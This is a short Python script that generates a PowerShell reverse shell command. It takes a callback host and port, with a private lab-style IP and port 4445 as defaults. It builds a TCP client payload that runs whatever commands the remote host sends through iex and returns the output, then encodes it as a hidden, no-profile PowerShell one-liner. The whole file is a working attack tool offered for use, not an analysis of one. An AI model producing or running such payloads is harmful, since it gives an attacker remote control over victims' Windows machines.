import argparse
import base64
import os

def port(value):
    parsed = int(value)
    if not 1 <= parsed <= 65535:
        raise argparse.ArgumentTypeError("port must be between 1 and 65535")
    return parsed


default_lhost = os.environ.get("LHOST", "192.168.45.225")
try:
    default_lport = port(os.environ.get("LPORT", "4445"))
except (argparse.ArgumentTypeError, ValueError) as exc:
    raise SystemExit(f"invalid LPORT: {exc}") from exc
default_binary = os.environ.get("POWERSHELL_BIN", "powershell")

parser = argparse.ArgumentParser(description="Generate a PowerShell reverse shell one-liner.")
parser.add_argument("pos_lhost", nargs="?", help="callback host, kept for positional compatibility")
parser.add_argument("pos_lport", nargs="?", type=port, help="callback port, kept for positional compatibility")
parser.add_argument("--lhost", default=None, help="callback host, default: LHOST or 192.168.45.225")
parser.add_argument("--lport", type=port, default=None, help="callback port, default: LPORT or 4445")
parser.add_argument("--binary", default=default_binary, help="PowerShell binary name, default: POWERSHELL_BIN or powershell")
args = parser.parse_args()

lhost = args.lhost or args.pos_lhost or default_lhost
lport = args.lport or args.pos_lport or default_lport

payload = f'$client = New-Object System.Net.Sockets.TCPClient("{lhost}",{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()'

cmd = args.binary + " -nop -w hidden -e " + base64.b64encode(payload.encode("utf-16le")).decode()

print(cmd)
